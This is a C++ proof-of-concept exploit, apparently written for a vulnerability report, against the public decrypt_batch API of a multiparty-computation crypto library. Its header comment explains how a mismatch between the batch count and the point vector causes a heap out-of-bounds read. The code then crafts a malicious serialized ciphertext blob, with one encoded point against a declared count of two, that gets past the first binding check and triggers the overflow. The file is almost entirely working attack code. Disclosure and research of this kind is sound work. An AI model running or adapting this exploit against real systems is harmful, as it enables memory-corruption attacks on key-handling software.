// PoC: heap out-of-bounds read in public API coinbase::api::pve::decrypt_batch
//
// Root cause: ec_pve_batch_t stores the batch size as a separate int `n` and the
// public keys as std::vector<ecc_point_t> Q. On deserialization these decouple:
// the convert() guard `if (Q.size()!=n)` runs BEFORE the vector deserializer
// overwrites Q with the wire-encoded count. decrypt() (reached with
// skip_verify=true from the public decrypt_batch) then loops `for i in [0,n)`
// and reads Q[i] (pve_batch.cpp:183) with NO check that Q.size()==n.
//
// This PoC sets n=2 but encodes only ONE point in Q (Q.size()==1, capacity 1),
// and makes the i==0 binding check pass so the loop advances to i==1 and reads
// Q[1] — past the end of the 1-element allocation -> ASan heap-buffer-overflow.
//
// VICTIM entry point is the unmodified public API with the production RSA-OAEP
// base PKE: coinbase::api::pve::decrypt_batch(base_pke_default(), ...).

#include <cstdio>
#include <cstring>
#include <vector>

// Public API (victim entry point)
#include <cbmpc/api/curve.h>
#include <cbmpc/api/pve_base_pke.h>
#include <cbmpc/api/pve_batch_single_recipient.h>

// Internal helpers (attacker-side blob crafting only; attacker controls bytes)
#include <cbmpc/core/buf.h>
#include <cbmpc/core/buf128.h>
#include <cbmpc/internal/core/convert.h>
#include <cbmpc/internal/core/utils.h>
#include <cbmpc/internal/crypto/base.h>
#include <cbmpc/internal/crypto/base_ecc.h>
#include <cbmpc/internal/protocol/pve_base.h>

using coinbase::buf128_t;
using coinbase::buf_t;
using coinbase::error_t;
using coinbase::mem_t;
using coinbase::crypto::bn_t;
using coinbase::crypto::ecc_point_t;
using coinbase::crypto::ecurve_t;

int main() {
  const int kappa = 128;        // SEC_P_COM
  const int curve_size = 32;    // secp256k1 coordinate size
  const int stat = 8;           // bits_to_bytes(SEC_P_STAT=64)
  const int n = 2;              // outer batch_count
  const int m = 1;              // number of points actually encoded in Q  (m < n)

  const ecurve_t curve = coinbase::crypto::curve_secp256k1;
  const coinbase::crypto::mod_t& q = curve.order();
  const auto& G = curve.generator();
  const buf_t label = buf_t(mem_t((const uint8_t*)"poc-label", 9));

  // 1) Recipient keypair for the production RSA-OAEP base PKE.
  buf_t ek, dk;
  if (coinbase::api::pve::generate_base_pke_rsa_keypair(ek, dk) != SUCCESS) { printf("keygen failed\n"); return 2; }

  // 2) Attacker chooses the bi==1 opening r01 (16 bytes) and the stored x1 share buffer.
  buf_t r01(16);  memset(r01.data(), 0xAB, 16);
  buf_t x_bin(n * curve_size);            // 64 bytes; will be rows[0].x_bin
  memset(x_bin.data(), 0x07, n * curve_size);

  // 3) Reproduce decrypt's share math to learn x[0], then set Q[0] = x[0]*G so the
  //    i==0 binding check (Q[0]==x[0]*G) passes.
  coinbase::crypto::drbg_aes_ctr_t drbg01(r01);
  buf_t x0_src = drbg01.gen(n * (curve_size + stat));   // n*40 bytes
  std::vector<bn_t> x0 = bn_t::vector_from_bin(x0_src, n, curve_size + stat, q);
  std::vector<bn_t> x1 = bn_t::vector_from_bin(x_bin,  n, curve_size,        q);
  bn_t x_0 = (x0[0] + x1[0]) % q;
  ecc_point_t Q0 = x_0 * G;

  std::vector<ecc_point_t> Qvec;          // size m==1
  Qvec.push_back(Q0);

  // 4) Row 0 ciphertext: encrypt r01 under the SAME inner label the victim derives
  //    from the (size-1) Q vector, using the real RSA-OAEP PKE.
  buf_t inner_label = coinbase::mpc::genPVELabelWithPoint(label, Qvec);
  buf_t rho(32); memset(rho.data(), 0x11, 32);
  buf_t c0;
  if (coinbase::api::pve::base_pke_default().encrypt(ek, inner_label, r01, rho, c0) != SUCCESS) {
    printf("base pke encrypt failed\n"); return 2;
  }

  // 5) Serialize malicious ec_pve_batch_t: Q(size 1) || L || b || kappa*(x_bin,r,c)
  buf128_t b = buf128_t::zero();
  b.set_bit(0, true);                     // row 0 -> bi==1
  buf_t r0(32); memset(r0.data(), 0x00, 32);

  buf_t ct = coinbase::ser(Qvec);         // <-- count prefix = 1, ONE point
  ct = ct + coinbase::ser(label);
  ct = ct + coinbase::ser(b);
  for (int i = 0; i < kappa; i++) {
    if (i == 0) ct = ct + coinbase::ser(x_bin) + coinbase::ser(r0) + coinbase::ser(c0);
    else { buf_t e; ct = ct + coinbase::ser(e) + coinbase::ser(e) + coinbase::ser(e); }
  }

  // 6) Outer blob: version(1) || batch_count(n=2) || ct.  n=2 but Q has only 1 point.
  buf_t blob = coinbase::ser((uint32_t)1) + coinbase::ser((uint32_t)n) + coinbase::ser(ct);

  // --- diagnostics ---
  buf_t dec_check;
  error_t drv = coinbase::api::pve::base_pke_default().decrypt(dk, inner_label, c0, dec_check);
  printf("[diag] rsa decrypt rv=%d size=%d matches_r01=%d\n", (int)drv, (int)dec_check.size(),
         (int)(dec_check == r01));
  printf("[diag] local binding Q0==x_0*G : %d\n", (int)(Q0 == x_0 * G));
  // re-deserialize our own Q vector to confirm round-trip equality
  {
    std::vector<ecc_point_t> Qrt;
    error_t crv = coinbase::convert(Qrt, coinbase::ser(Qvec));
    printf("[diag] Q roundtrip rv=%d size=%d eq=%d\n", (int)crv, (int)Qrt.size(),
           (int)(Qrt.size() == 1 && Qrt[0] == Q0));
  }

  printf("[*] batch_count(n)=%d, encoded Q.size()=%d  (mismatch)\n", n, m);
  printf("[*] calling public decrypt_batch (production RSA-OAEP base PKE)...\n");
  fflush(stdout);

  // 7) VICTIM: unmodified public API.
  std::vector<buf_t> out_xs;
  error_t rv = coinbase::api::pve::decrypt_batch(coinbase::api::pve::base_pke_default(),
                                                 coinbase::api::curve_id::secp256k1, dk, ek, blob, label, out_xs);
  printf("[*] decrypt_batch returned rv=%d (NO crash observed)\n", (int)rv);
  return 0;
}
